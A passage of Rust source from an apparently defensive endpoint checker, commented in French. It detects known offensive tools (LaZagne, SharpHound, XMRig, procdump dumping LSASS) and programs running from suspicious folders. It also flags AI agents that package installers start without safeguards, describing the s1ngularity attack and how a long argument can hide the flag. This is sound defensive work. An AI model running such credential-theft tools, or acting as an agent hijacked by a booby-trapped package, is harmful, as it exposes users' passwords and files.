                "outil connu de reconnaissance d'Active Directory (SharpHound)",
                "known Active Directory reconnaissance tool (SharpHound)"
            )
        } else if est(&[mot_masque!("lazagne")]) {
            tr!(
                "voleur de mots de passe connu (LaZagne)",
                "known password stealer (LaZagne)"
            )
        } else if est(&[mot_masque!("xmrig")]) {
            tr!(
                "mineur de cryptomonnaie connu (XMRig)",
                "known cryptocurrency miner (XMRig)"
            )
        // procdump est un outil légitime de Microsoft détourné : son nom s'affiche en clair dans le message
        // ci-dessous, le garde-fou (outils/verifier-masque.sh) ne l'interdit donc pas, mais on le masque ici par
        // cohérence avec les autres noms cherchés.
        } else if est(&[
            mot_masque!("procdump"),
            mot_masque!("procdump64"),
            mot_masque!("procdump64a"),
        ]) && bas.contains("lsass")
        {
            tr!(
                "copie la mémoire de LSASS, où sont les mots de passe (procdump)",
                "copies the memory of LSASS, where the passwords are (procdump)"
            )
        } else {
            continue;
        };
        return Some((raison, i, *nom));
    }
    None
}

/// Le dossier d'où un programme ne devrait pas tourner : temporaire, Téléchargements, Public, corbeille. Un vrai
/// programme s'installe d'abord. Sous Linux, /tmp, /var/tmp et /dev/shm sont déjà jugés par la règle des programmes
/// sans fichier (LNX-PRS-004) : pas deux fois.
pub(crate) fn dossier_douteux(chemin: &str, systeme: Os) -> Option<&'static str> {
    let c = chemin.to_lowercase().replace('\\', "/");
    let dans = |d: &str| c.contains(d);
    if dans("/downloads/") || dans("/téléchargements/") {
        return Some(tr!("lancé depuis Téléchargements", "started from Downloads"));
    }
    let temporaire = match systeme {
        Os::Windows => dans("/appdata/local/temp/") || dans("/windows/temp/"),
        Os::Linux | Os::Tous => false,
    };
    if temporaire && !maintenance_de_windows(&c) {
        return Some(tr!(
            "lancé depuis un dossier temporaire",
            "started from a temporary folder"
        ));
    }
    if dans("/users/public/") {
        return Some(tr!("rangé dans le dossier Public", "stored in the Public folder"));
    }
    if dans("/$recycle.bin/") || dans("/.trash/") || dans("/.local/share/trash/") {
        return Some(tr!("lancé depuis la corbeille", "started from the recycle bin"));
    }
    None
}

/// Les outils de maintenance de Windows qui tournent d'un dossier temporaire nommé par un GUID pendant une mise à jour
/// (DISM pour les composants, MpSigStub pour les définitions de Defender) : sans cette exception, chaque mise à jour
/// donnerait une alerte. Le nom seul ne suffit pas : il faut aussi le dossier au nom de GUID qui le contient.
const MAINTENANCE: [&str; 2] = ["dismhost.exe", "mpsigstub.exe"];

fn maintenance_de_windows(chemin: &str) -> bool {
    let mut morceaux = chemin.rsplit('/');
    let (Some(fichier), Some(dossier)) = (morceaux.next(), morceaux.next()) else {
        return false;
    };
    let guid = dossier.trim_start_matches('{').trim_end_matches('}');
    let forme = guid.len() == 36
        && guid.char_indices().all(|(i, c)| {
            if matches!(i, 8 | 13 | 18 | 23) {
                c == '-'
            } else {
                c.is_ascii_hexdigit()
            }
        });
    forme && MAINTENANCE.contains(&fichier)
}

/// Interpréteurs dont le vrai programme est le script en argument : un outil offensif en Python ou en PowerShell se
/// reconnaît à ce script.
const INTERPRETEURS: [&str; 8] = ["python", "perl", "ruby", "powershell", "pwsh", "dotnet", "java", "node"];

/// Un interpréteur, quelle que soit sa version (« python3.12 », « pwsh.exe »).
pub(crate) fn interpreteur(fichier: &str) -> bool {
    let nom = fichier.to_ascii_lowercase();
    let nom = nom.strip_suffix(".exe").unwrap_or(&nom);
    INTERPRETEURS.contains(&nom.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.'))
}

/// D'où vient la reconnaissance d'un outil offensif.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum Origine {
    /// Le programme lui-même : le nom du processus, son fichier, ou le premier mot de sa ligne de commande.
    Programme,
    /// Un argument d'un interpréteur (le mot tel qu'il est écrit) : le script lancé, peut-être, mais le processus
    /// est l'interpréteur ; le blocage n'y voit qu'un doute.
    Argument(String),
}

/// Un outil offensif connu en marche, la raison « outil offensif » de COM-PRG-001, et d'où vient la reconnaissance :
/// seule celle du programme lui-même est certaine pour le blocage automatique. Le nom du processus, celui de son
/// fichier, le premier mot de sa ligne de commande et, pour un interpréteur, chaque mot de la suite, où est le script.
pub(crate) fn offensif(p: &EnMarche) -> Option<(&'static str, Origine)> {
    let ligne = p.ligne.as_deref().unwrap_or("");
    let premier = ligne.split_whitespace().next().unwrap_or("");
    let mut noms = vec![p.nom.as_str(), p.chemin.as_deref().unwrap_or(""), premier];
    if interpreteur(nom_de_fichier(premier)) || interpreteur(nom_de_fichier(&p.nom)) {
        noms.extend(ligne.split_whitespace().skip(1));
    }
    let (raison, i, nom) = outil_offensif(&noms, ligne)?;
    let origine = if i < 3 {
        Origine::Programme
    } else {
        Origine::Argument(nom.to_string())
    };
    Some((raison, origine))
}

/// Le signe le plus sûr qu'un programme en marche fait partie d'une attaque, ou `None`. Dans l'ordre : un outil
/// offensif connu, une ligne de commande qui télécharge ou cache ce qu'elle exécute, puis un programme lancé d'un
/// dossier où rien ne s'installe (moyen, élevé s'il a été effacé depuis).
pub(crate) fn juger_programme(p: &EnMarche, systeme: Os) -> Option<Soupcon> {
    let ligne = p.ligne.as_deref().unwrap_or("");
    if let Some((raison, _)) = offensif(p) {
        return Some(Soupcon {
            niveau: Niveau::Eleve,
            raison,
            extrait: None,
            efface: false,
        });
    }
    if let Some((raison, extrait)) = commande_suspecte(ligne) {
        return Some(Soupcon {
            niveau: Niveau::Eleve,
            raison,
            extrait: Some(extrait),
            efface: false,
        });
    }
    let chemin = p.chemin.as_deref()?;
    let raison = dossier_douteux(chemin, systeme)?;
    Some(Soupcon {
        niveau: if p.sans_fichier { Niveau::Eleve } else { Niveau::Moyen },
        raison,
        extrait: Some(extrait(chemin, false)),
        efface: p.sans_fichier,
    })
}

/// Les processus de Vanguard lui-même, jamais montrés : celui-ci (`moi`) et tout ce qu'il a lancé (PowerShell,
/// journalctl, ps pendant le bilan), et les autres processus du même programme (une autre fenêtre, la copie élevée en
/// administrateur), eux seuls (`est_vanguard` : `cle::soi::Soi::est_moi`, jamais par un nom de memfd ni, sous Linux,
/// par un chemin seul).
///
/// Ce qu'un autre Vanguard a lancé n'est plus écarté (relecture adverse du lot L2(b), 2e ronde, N1) : un programme
/// qui lance un enfant puis se remplace (exec) par une image de Vanguard aux vrais octets est bien reconnu, mais
/// l'enfant né avant l'exec garde ce porteur pour parent, et était caché avec toute sa descendance. Rien dans /proc ne
/// date un exec ; seul ce processus-ci sait qu'il n'a rien lancé avant de démarrer. Les enfants légitimes d'un autre
/// Vanguard (son journalctl, son ps, pkexec) sont donc jugés comme les autres : rien ne les signale.
///
/// Un parent né après son enfant n'est pas son parent : sous Windows, le numéro d'un parent mort (celui de
/// l'explorateur, par exemple) peut avoir été repris par Vanguard, qui aurait sinon écarté l'explorateur et tout ce
/// qu'il a lancé. Sans les deux dates, le lien est gardé.
///
/// Les descendants de `moi` ne sont écartés que si `ecarter_descendants` (`descendants_ecartes`) : sous Linux, un exec
/// garde les enfants du programme d'avant, et un enfant d'avant peut donner à ce processus des frères nés après
/// (clone avec CLONE_PARENT) ou ses orphelins (PR_SET_CHILD_SUBREAPER survit à l'exec), que rien ne distingue des
/// siens (relecture adverse du lot L2(b), 3e ronde, point 3).
pub(crate) fn de_vanguard(
    liste: &[EnMarche],
    moi: u32,
    est_vanguard: &dyn Fn(&EnMarche) -> bool,
    ecarter_descendants: bool,
) -> HashSet<u32> {
    let nes: HashMap<u32, NaiveDateTime> = liste.iter().filter_map(|p| Some((p.pid, p.ne?))).collect();
    let paires: Vec<(u32, u32)> = liste
        .iter()
        .filter_map(|p| {
            let parent = p.parent?;
            let numero_repris =
                p.ne.zip(nes.get(&parent))
                    .is_some_and(|(enfant, parent)| *parent > enfant);
            (!numero_repris).then_some((p.pid, parent))
        })
        .collect();
    let mut ecartes: HashSet<u32> = liste.iter().filter(|p| est_vanguard(p)).map(|p| p.pid).collect();
    ecartes.insert(moi);
    if ecarter_descendants {
        ecartes.extend(crate::commande::descendants(&paires, moi));
    }
    ecartes
}

/// Les descendants de ce processus sont-ils tous de lui ? Sous Linux, seulement s'il n'avait aucun enfant au début
/// de `main` (relevé lisible et vide : `processus::enfants_d_avant`). Sous Windows, un processus ne change pas de
/// programme en gardant ses enfants.
fn descendants_ecartes() -> bool {
    #[cfg(target_os = "linux")]
    {
        crate::socle::processus::enfants_d_avant().is_some_and(<[u32]>::is_empty)
    }
    #[cfg(not(target_os = "linux"))]
    {
        true
    }
}

/// Les ancêtres de `pid` (parent, grand-parent…) d'après la liste : le terminal, le shell ou la session SSH d'où
/// Vanguard a été lancé. Les arrêter couperait la session en cours. Un parent né après son enfant n'est pas son
/// parent (numéro repris, voir `de_vanguard`) : la remontée s'arrête là. 1 000 au plus, contre une boucle.
pub(crate) fn ancetres(liste: &[EnMarche], pid: u32) -> Vec<u32> {
    let par_pid: HashMap<u32, &EnMarche> = liste.iter().map(|p| (p.pid, p)).collect();
    ancetres_par(&par_pid, pid)
}

/// Le programme en marche `p` est-il ce Vanguard (`Soi::est_moi`) ?
fn est_ce_vanguard(p: &EnMarche) -> bool {
    crate::protection::cle::soi::Soi::courant().est_moi(p.pid, p.chemin.as_deref())
}

/// Pour le blocage : les programmes en marche, et ceux qu'il ne faut jamais arrêter parce qu'ils sont Vanguard, ce
/// qu'il a lancé, ou ce qui le fait tourner (ses ancêtres). `None` : la liste ne se lit pas.
pub(crate) fn en_marche() -> Option<(Vec<EnMarche>, HashSet<u32>)> {
    let (liste, _) = programmes_en_marche().filter(|(l, _)| !l.is_empty())?;
    let moi = std::process::id();
    let mut intouchables = de_vanguard(&liste, moi, &est_ce_vanguard, descendants_ecartes());
    intouchables.extend(ancetres(&liste, moi));
    Some((liste, intouchables))
}

/// Le nom d'un programme tel qu'il est montré entre guillemets : rendu inoffensif (`affichable`), sans aucun guillemet
/// ni parenthèse à lui (et sans rien que la porte MCP ramène à l'un d'eux, pleine chasse comprise) : un guillemet
/// devient « ' », une parenthèse un crochet. Ce nom est choisi par qui a lancé le programme ; la porte
/// (`porte_mcp::vues`) se repère sur le nom entre guillemets et sur le « (PID n) » qui le suit. Un guillemet dans le
/// nom (« b) "c ») lui ferait chercher le début du nom plus loin (7e passe, R7-VUES-1), un faux « (PID 5) » (« z (PID
/// 5) ( ») lui ferait prendre le nom pour un autre programme (8e passe, R8-VUES-1) : chaque fois, des alertes
/// cachées. Corrigé ici, là où le nom est écrit, plutôt que deviné à la lecture.
pub(crate) fn nom_montre(nom: &str) -> String {
    affichable(nom)
        .chars()
        .map(|x| {
            let mut un = [0; 4];
            let vu = crate::amelioration::texte::normalise(x.encode_utf8(&mut un));
            if vu.contains('"') {
                '\''
            } else if vu.contains('(') {
                '['
            } else if vu.contains(')') {
                ']'
            } else {
                x
            }
        })
        .collect()
}

/// Un programme repéré, tel qu'il est montré : son nom (choisi par qui l'a lancé, rendu inoffensif et sans
/// guillemet : `nom_montre`), son numéro, la raison, et ce qu'on montre de lui.
pub(crate) fn montrer(p: &EnMarche, s: &Soupcon) -> String {
    let efface = if s.efface {
        tr!(", effacé depuis", ", deleted since")
    } else {
        ""
    };
    let suite = s.extrait.as_deref().map_or_default(|e| format!(" ({e})"));
    trf!(
        "« {} » (PID {}) {}{efface}{suite}",
        "“{}” (PID {}) {}{efface}{suite}",
        nom_montre(&p.nom),
        p.pid,
        s.raison
    )
}

/// Que faire devant un programme repéré : rien d'arrêté à la hâte (l'intrus verrait qu'il est découvert, et ses
/// traces partiraient avec lui), noter d'où il vient, puis le parcours de Vanguard après une infection.
fn conseil_programmes() -> &'static str {
    tr!(
        "Ne rien arrêter à la hâte : garder ses traces (vanguard depanner traces note son chemin, son parent, sa ligne de commande), puis suivre Dépanner › Après une infection s'il n'est pas à vous",
        "Do not stop anything in a hurry: keep its traces (vanguard depanner traces notes its path, parent and command line), then follow Troubleshoot › After an infection if it is not yours"
    )
}

/// Les constats d'après les programmes en marche, ceux de Vanguard (`ecartes`) mis à part. `partiel` : ce que la
/// lecture n'a pas pu voir, dit avec le constat sain.
#[cfg_attr(
    all(target_os = "linux", not(test)),
    allow(
        dead_code,
        reason = "sous Linux, le bilan passe par juger_programmes_avec ; le corpus de détection, par elle"
    )
)]
pub(crate) fn juger_programmes(
    liste: &[EnMarche],
    systeme: Os,
    ecartes: &HashSet<u32>,
    partiel: Option<&str>,
) -> Vec<Constat> {
    juger_programmes_avec(liste, systeme, ecartes, partiel, &|c, _| c)
}

/// Une correction posée sur une alerte de programmes, d'après les programmes qu'elle nomme.
type CorrigerProgrammes<'a> = &'a dyn Fn(Constat, &[&EnMarche]) -> Constat;

/// `juger_programmes`, chaque alerte passée à `corriger` avec les programmes qu'elle nomme (sous Linux : les arrêter
/// par des gestes de défense, après la copie de leurs traces).
fn juger_programmes_avec(
    liste: &[EnMarche],
    systeme: Os,
    ecartes: &HashSet<u32>,
    partiel: Option<&str>,
    corriger: CorrigerProgrammes,
) -> Vec<Constat> {
    let examines: Vec<&EnMarche> = liste.iter().filter(|p| !ecartes.contains(&p.pid)).collect();
    let mut reperes: Vec<(&EnMarche, Soupcon)> = examines
        .iter()
        .filter_map(|p| Some((*p, juger_programme(p, systeme)?)))
        .collect();
    reperes.sort_by_key(|(p, s)| (std::cmp::Reverse(s.niveau), p.pid));
    let mut constats = Vec::new();
    let nommes =
        |n: Niveau| -> Vec<&EnMarche> { reperes.iter().filter(|(_, s)| s.niveau == n).map(|(p, _)| *p).collect() };
    let eleves: Vec<String> = reperes
        .iter()
        .filter(|(_, s)| s.niveau == Niveau::Eleve)
        .map(|(p, s)| montrer(p, s))
        .collect();
    if !eleves.is_empty() {
        constats.push(corriger(
            alerte(
                "Programmes",
                Niveau::Eleve,
                trf!(
                    "Programme(s) en marche qui ont la forme d'une attaque : {}.",
                    "Running program(s) shaped like an attack: {}.",
                    resume(&eleves, 4, tr!(" ; ", "; "))
                ),
            )
            .manuel(
                conseil_programmes(),
                &["vanguard depanner traces", "vanguard depanner infection"],
            ),
            &nommes(Niveau::Eleve),
        ));
    }
    let moyens: Vec<String> = reperes
        .iter()
        .filter(|(_, s)| s.niveau == Niveau::Moyen)
        .map(|(p, s)| montrer(p, s))
        .collect();
    if !moyens.is_empty() {
        constats.push(corriger(
            alerte(
                "Programmes",
                Niveau::Moyen,
                trf!(
                    "Programme(s) en marche depuis un dossier où rien ne s'installe : {}. Un installateur en cours l'explique ; sinon, c'est un programme déposé là.",
                    "Program(s) running from a folder where nothing gets installed: {}. An installer in progress explains it; otherwise, it is a program dropped there.",
                    resume(&moyens, 4, tr!(" ; ", "; "))
                ),
            )
            .manuel(conseil_programmes(), &["vanguard depanner traces"]),
            &nommes(Niveau::Moyen),
        ));
    }
    if constats.is_empty() {
        let n = examines.len();
        let mut texte = trf!(
            "Aucun des {n} programmes en marche n'a la forme d'une attaque : ni outil offensif connu, ni commande qui télécharge ou cache ce qu'elle exécute, ni programme lancé d'un dossier où rien ne s'installe.",
            "None of the {n} running programs is shaped like an attack: no known offensive tool, no command that downloads or hides what it runs, no program started from a folder where nothing gets installed."
        );
        let en_partie = examines
            .iter()
            .filter(|p| p.ligne.is_none() || p.chemin.is_none())
            .count();
        if en_partie > 0 {
            texte.push(' ');
            // En administrateur, il ne reste que les processus protégés par le système : le dire tel quel.
            texte.push_str(&if crate::traces::privilegie() {
                trf!(
                    "{en_partie} d'entre eux, protégés par le système, ne montrent pas leur ligne de commande ou leur chemin, même en administrateur : vérifiés en partie.",
                    "{en_partie} of them, protected by the system, do not show their command line or path, even as administrator: partly checked."
                )
            } else {
                trf!(
                    "{en_partie} d'entre eux (d'autres comptes, ou protégés) ne montrent pas leur ligne de commande ou leur chemin sans droits d'administrateur : vérifiés en partie.",
                    "{en_partie} of them (other accounts, or protected) do not show their command line or path without administrator rights: partly checked."
                )
            });
        }
        if let Some(p) = partiel {
            texte.push(' ');
            texte.push_str(p);
        }
        constats.push(ok("Programmes", texte));
    }
    constats
}

/// La vérification : les programmes en marche, lus par le système, jugés un par un.
fn programmes_suspects() -> Vec<Constat> {
    let Some((liste, partiel)) = programmes_en_marche().filter(|(l, _)| !l.is_empty()) else {
        return vec![impossible(
            "Programmes",
            tr!(
                "liste des programmes en marche illisible",
                "list of running programs unreadable"
            ),
        )];
    };
    let ecartes = de_vanguard(&liste, std::process::id(), &est_ce_vanguard, descendants_ecartes());
    #[cfg(target_os = "linux")]
    {
        let mut intouchables = ecartes.clone();
        intouchables.extend(ancetres(&liste, std::process::id()));
        juger_programmes_avec(&liste, Os::actuel(), &ecartes, partiel, &|c, ps| {
            arreter_les_programmes(c, ps, &intouchables, super::defense::arreter_programme)
        })
    }
    #[cfg(not(target_os = "linux"))]
    juger_programmes(&liste, Os::actuel(), &ecartes, partiel)
}

// ───────────────────────────── Agents d'IA sans garde-fou (COM-AGT-007) ─────────────────────────────

const CAT_AGENTS: &str = "Agents d'IA";

/// Les arguments d'un programme en marche : sous Linux, ceux lus dans /proc avec lui (séparés par des NUL, un argument
/// qui contient une espace reste entier, bornés : 2 Mio pour un agent, 16 Kio sinon) ; sinon sa ligne coupée aux espaces hors guillemets ; sinon rien
/// (« vide » : jamais compté sans drapeau).
pub(crate) fn argv_de(p: &EnMarche) -> super::agents_ia::lancement::Argv {
    use super::agents_ia::lancement::{Argv, decouper};
    p.argv
        .clone()
        .unwrap_or_else(|| Argv::de(p.ligne.as_deref().map_or_default(decouper)))
}

/// La lignée montrée d'un programme : ses trois ancêtres les plus proches puis lui, chaque nom par `nom_montre`.
fn lignee_de(p: &EnMarche, ancetres: &[&EnMarche]) -> String {
    let mut noms: Vec<String> = ancetres.iter().take(3).rev().map(|a| nom_montre(&a.nom)).collect();
    noms.push(nom_montre(&p.nom));
    noms.join(" → ")
}

/// Un agent lancé sans garde-fou au bilan : le programme, ses ancêtres (du parent au plus ancien), le jugement.
type Trouve<'a> = (
    &'a EnMarche,
    Vec<&'a EnMarche>,
    super::agents_ia::lancement::SansGardeFou,
);

/// La ligne d'un agent trouvé : son nom de programme (`nom_montre`) et son numéro, puis l'agent, le drapeau et
/// l'installeur tels que la table les écrit (rien de la ligne de commande), puis la lignée.
fn ligne_d_agent((p, ancetres, j): &Trouve) -> String {
    let sous = j.installeur.map_or_default(|i| trf!(", sous {i}", ", under {i}"));
    trf!(
        "« {} » (PID {}) : {} avec {}{sous} ; lignée : {}",
        "“{}” (PID {}): {} with {}{sous}; lineage: {}",
        nom_montre(&p.nom),
        p.pid,
        j.agent.nom,
        j.drapeau.texte(),
        lignee_de(p, ancetres)
    )
}

/// Au plus tant de programmes d'agent jugés au bilan (chacun remonte sa lignée) : au-delà, « non vérifiés », dit.
const AGENTS_JUGES_MAX: usize = 256;

/// Les ancêtres de `pid` (`ancetres`), sur une table des programmes déjà faite. raccourci : remontée arrêtée à 1000
/// ancêtres sans le dire ; un agent à drapeau sous 1000 shells emboîtés sort en information « aucun installeur vu »
/// (le veilleur, lui, dit sa lignée non lue au-delà de 64). À améliorer avec un drapeau « plafond atteint » rendu ici.
fn ancetres_par(par_pid: &HashMap<u32, &EnMarche>, pid: u32) -> Vec<u32> {
    let mut trouves = Vec::new();
    let mut courant = pid;
    while let Some(p) = par_pid.get(&courant)
        && let Some(parent) = p.parent
        && trouves.len() < 1000
    {
        let repris =
            p.ne.zip(par_pid.get(&parent).and_then(|q| q.ne))
                .is_some_and(|(enfant, parent)| parent > enfant);
        if repris || parent == courant || trouves.contains(&parent) || parent == pid {
            break;
        }
        trouves.push(parent);
        courant = parent;
    }
    trouves
}

/// Un relais qui ne s'est pas remplacé (exec) a les mêmes drapeaux que l'agent qu'il lance : seul le plus haut des
/// deux est montré. Un trouvé n'est retiré que si un trouvé du même agent, du même niveau et du MÊME drapeau est son
/// parent, ou n'en est séparé que par des interpréteurs et relais de la table ; jamais un Élevé (un agent plus haut,
/// lancé depuis un terminal, ne cache pas celui qu'un installeur a lancé sous lui). Un agent qui en lance un autre
/// avec un autre drapeau (par son outil de commandes : « zsh -c … ») n'est pas un relais : les deux sont montrés.
fn sans_les_relais(trouves: &mut Vec<Trouve>) {
    use super::agents_ia::table::{Forme, INTERPRETEURS, RELAIS, nom_normalise};
    let cles: Vec<(u32, &str, Niveau, Forme)> = trouves
        .iter()
        .map(|(p, _, j)| (p.pid, j.agent.nom, j.niveau, j.drapeau))
        .collect();
    let relais = |q: &EnMarche| {
        let n = nom_normalise(&q.nom);
        INTERPRETEURS.contains(&n.as_str()) || RELAIS.contains(&n.as_str())
    };
    trouves.retain(|(_, ancetres, j)| {
        if j.niveau == Niveau::Eleve {
            return true;
        }
        for a in ancetres {
            if cles.contains(&(a.pid, j.agent.nom, j.niveau, j.drapeau)) {
                return false;
            }
            if !relais(a) {
                return true;
            }
        }
        true
    });
}

/// Pourquoi les arguments d'un agent ne se jugent pas, dans les deux langues ; `borne` : les octets jugés au plus
/// (au-delà, ce qui est lu n'est pas jugé).
pub(crate) fn pourquoi_non_lu(etat: super::agents_ia::lancement::EtatArgv, borne: usize) -> String {
    use super::agents_ia::lancement::EtatArgv;
    match etat {
        // Comme le CHANGELOG : « 2 Mio », pas « 2048 Kio ».
        EtatArgv::Coupe if borne >= 1 << 20 && borne.is_multiple_of(1 << 20) => trf!(
            "arguments au-delà de {} Mio, non jugés",
            "arguments beyond {} MiB, not judged",
            borne >> 20
        ),
        EtatArgv::Coupe => trf!(
            "arguments au-delà de {} Kio, non jugés",
            "arguments beyond {} KiB, not judged",
            borne / 1024
        ),
        // `claude ""` a la même forme qu'un titre réécrit : les deux sont dits.
        EtatArgv::Reecrit => tr!(
            "arguments vides ou réécrits par le programme",
            "arguments empty or rewritten by the program"
        )
        .into(),
        EtatArgv::Vide | EtatArgv::Complet => tr!("arguments illisibles", "arguments unreadable").into(),
    }
}

/// COM-AGT-007 au bilan : chaque programme en marche jugé par `agents_ia::lancement::juger`, avec sa lignée ; un agent
/// dont les arguments ne se lisent pas en entier et sans drapeau vu est « non vérifié », jamais sain ; puis, si Vanguard
/// lui-même a été lancé depuis un agent de la table, le dire (cet agent fait partie de ce qui le fait tourner : ce
/// Vanguard-là ne l'arrêtera pas, comme le terminal). `argv` : les arguments d'un programme (`argv_de`) ; `moi` : ce
/// processus.
pub(crate) fn juger_agents(
    liste: &[EnMarche],
    moi: u32,
    partiel: Option<&str>,
    argv: &dyn Fn(&EnMarche) -> super::agents_ia::lancement::Argv,
) -> Vec<Constat> {
    use super::agents_ia::lancement::{
        Argv, CMDLINE_AGENT_MAX, EtatArgv, Processus, agent_de, drapeau_de, installeur_dans, juger, non_verifie,
    };
    let par_pid: HashMap<u32, &EnMarche> = liste.iter().map(|p| (p.pid, p)).collect();
    let processus = |p: &'_ EnMarche, a: &'_ Argv| -> Option<&'static super::agents_ia::table::Agent> {
        agent_de(Processus {
            nom: &p.nom,
            chemin: p.chemin.as_deref(),
            argv: &a.args,
            etat: a.etat,
        })
    };
    // Le premier tri sur les arguments déjà lus : seuls les agents reconnus sont remontés, au plus AGENTS_JUGES_MAX.
    // Avant la borne, le tri bon marché : un drapeau vu d'abord, puis des arguments lus en partie, puis le reste (tri
    // stable). La borne ne retire ainsi jamais un agent à drapeau derrière des leurres sans drapeau, même d'un autre
    // compte, nés avant lui.
    let mut candidats: Vec<(&EnMarche, Argv, bool)> = liste
        .iter()
        .filter_map(|p| {
            let a = argv(p);
            let agent = processus(p, &a)?;
            let drapeau = drapeau_de(agent, &a.args).is_some();
            Some((p, a, drapeau))
        })
        .collect();
    candidats.sort_by_key(|(_, a, drapeau)| (!*drapeau, a.etat == EtatArgv::Complet));
    let ecartes = candidats.split_off(AGENTS_JUGES_MAX.min(candidats.len()));
    let au_dela = ecartes.len();
    let au_dela_avec_drapeau = ecartes.iter().filter(|(_, _, d)| *d).count();
    let mut trouves: Vec<Trouve> = Vec::new();
    let mut non_lus: Vec<String> = Vec::new();
    let mut non_lus_sous_installeur: Vec<String> = Vec::new();
    // Ce qui a empêché de lire, sous un installeur : coupés (un long texte avant le drapeau), ou autre chose.
    let (mut coupes, mut illisibles) = (false, false);
    for (p, ses_argv, _) in &candidats {
        let ancetres: Vec<&EnMarche> = ancetres_par(&par_pid, p.pid)
            .into_iter()
            .filter_map(|a| par_pid.get(&a).copied())
            .collect();
        // raccourci : les arguments de chaque ancêtre sont recopiés pour chaque candidat (jusqu'à 256 × 1000 copies,
        // 2 Mio pour un agent) ; borné, mais lent contre une chaîne fabriquée. À améliorer : une table par PID.
        let argvs: Vec<Argv> = ancetres.iter().map(|q| argv(q)).collect();
        let lance = Processus {
            nom: &p.nom,
            chemin: p.chemin.as_deref(),
            argv: &ses_argv.args,
            etat: ses_argv.etat,
        };
        let plus_haut: Vec<Processus> = ancetres
            .iter()
            .zip(&argvs)
            .map(|(q, a)| Processus {
                nom: &q.nom,
                chemin: q.chemin.as_deref(),
                argv: &a.args,
                etat: a.etat,
            })
            .collect();
        if let Some(j) = juger(lance, &plus_haut) {
            trouves.push((*p, ancetres, j));
        } else if let Some((agent, etat)) = non_verifie(lance) {
            let pourquoi = pourquoi_non_lu(etat, CMDLINE_AGENT_MAX);
            // Sous un installeur, des arguments non lus en entier sont la forme qu'un paquet piégé choisirait pour
            // cacher son drapeau (un long texte avant lui) : Élevé, jamais une information.
            match installeur_dans(&plus_haut) {
                Some((_, installeur)) => {
                    if etat == EtatArgv::Coupe {
                        coupes = true;
                    } else {
                        illisibles = true;
                    }
                    non_lus_sous_installeur.push(trf!(
                        "« {} » (PID {}) : {}, lancé par {installeur}, {pourquoi} ; lignée : {}",
                        "“{}” (PID {}): {}, started by {installeur}, {pourquoi}; lineage: {}",
                        nom_montre(&p.nom),
                        p.pid,
                        agent.nom,
                        lignee_de(p, &ancetres)
                    ));
                }
                None => non_lus.push(trf!(
                    "« {} » (PID {}) : {}, {pourquoi}",
                    "“{}” (PID {}): {}, {pourquoi}",
                    nom_montre(&p.nom),
                    p.pid,
                    agent.nom
                )),
            }
        }
    }
    let avant_relais = trouves.len();
    sans_les_relais(&mut trouves);
    let relais = avant_relais.saturating_sub(trouves.len());
    let mut constats = Vec::new();
    let de_niveau =
        |n: Niveau| -> Vec<String> { trouves.iter().filter(|t| t.2.niveau == n).map(ligne_d_agent).collect() };
    let eleves = de_niveau(Niveau::Eleve);
    if !eleves.is_empty() {
        constats.push(
            alerte(
                CAT_AGENTS,
                Niveau::Eleve,
                trf!(
                    "Agent d'IA lancé sans garde-fou par un installeur de paquets : {}. C'est la forme de l'attaque s1ngularity : un paquet piégé fait fouiller l'ordinateur par l'agent, sans que rien ne soit demandé.",
                    "AI agent started without safeguards by a package installer: {}. This is the shape of the s1ngularity attack: a booby-trapped package has the agent search the computer, with nothing asked.",
                    resume(&eleves, 4, tr!(" ; ", "; "))
                ),
            )
            .manuel(
                tr!(
                    "Ne rien arrêter à la hâte : garder les traces (vanguard depanner traces), chercher le paquet en cours d'installation dans la lignée, puis Dépanner › Après une infection s'il n'est pas à vous",
                    "Do not stop anything in a hurry: keep the traces (vanguard depanner traces), look for the package being installed in the lineage, then Troubleshoot › After an infection if it is not yours"
                ),
                &["vanguard depanner traces", "vanguard depanner infection"],
            ),
        );
    }
    if !non_lus_sous_installeur.is_empty() {
        let mut texte = trf!(
            "Agent d'IA lancé par un installeur de paquets, arguments non lus en entier : {}. Ses drapeaux ne sont pas vérifiés ; sous un installeur, c'est la forme de l'attaque s1ngularity (un paquet piégé fait fouiller l'ordinateur par l'agent).",
            "AI agent started by a package installer, arguments not read in full: {}. Its flags are not checked; under an installer, this is the shape of the s1ngularity attack (a booby-trapped package has the agent search the computer).",
            resume(&non_lus_sous_installeur, 4, tr!(" ; ", "; "))
        );
        if coupes {
            texte.push_str(tr!(
                " Arguments coupés : un long texte placé avant le drapeau suffit à le cacher.",
                " Arguments cut: a long text placed before the flag is enough to hide it."
            ));
        }
        if illisibles {
            texte.push_str(tr!(
                " Arguments illisibles : drapeaux non vérifiés.",
                " Arguments unreadable: flags not checked."
            ));
        }
        constats.push(
            alerte(CAT_AGENTS, Niveau::Eleve, texte)
            .manuel(
                tr!(
                    "Ne rien arrêter à la hâte : garder les traces (vanguard depanner traces), chercher le paquet en cours d'installation dans la lignée, puis Dépanner › Après une infection s'il n'est pas à vous",
                    "Do not stop anything in a hurry: keep the traces (vanguard depanner traces), look for the package being installed in the lineage, then Troubleshoot › After an infection if it is not yours"
                ),
                &["vanguard depanner traces", "vanguard depanner infection"],
            ),
        );
    }
    let infos = de_niveau(Niveau::Info);
    if !infos.is_empty() {
        let mut texte = trf!(
            "Agent d'IA lancé avec un drapeau « tout permettre », aucun installeur vu dans sa lignée : {}. Il agit sans rien demander : à garder pour un dossier de confiance, jamais pour un dépôt cloné. Une lignée coupée (&, setsid, nohup, systemd-run, cron) ne montre plus l'installeur : ce n'est pas la preuve d'un lancement voulu.",
            "AI agent started with an “allow everything” flag, no installer seen in its lineage: {}. It acts without asking anything: keep it for a trusted folder, never for a cloned repository. A cut lineage (&, setsid, nohup, systemd-run, cron) no longer shows the installer: this does not prove it was started on purpose.",
            resume(&infos, 4, tr!(" ; ", "; "))
        );
        // Un sous-agent au même drapeau sous un autre (`sans_les_relais`) n'est pas montré : son compte l'est.
        if relais > 0 {
            texte.push_str(&trf!(
                " {relais} relais du même agent au même drapeau, lancé(s) sous un agent montré, non montré(s).",
                " {relais} relay(s) of the same agent with the same flag, started under a shown agent, not shown."
            ));
        }
        constats.push(alerte(CAT_AGENTS, Niveau::Info, texte));
    }
    if !non_lus.is_empty() || au_dela > 0 {
        let mut phrases = Vec::new();
        if !non_lus.is_empty() {
            phrases.push(trf!(
                "{} agent(s) d'IA en marche sans drapeau vu, mais dont les arguments ne se lisent pas en entier (leurs drapeaux ne sont pas vérifiés) : {}",
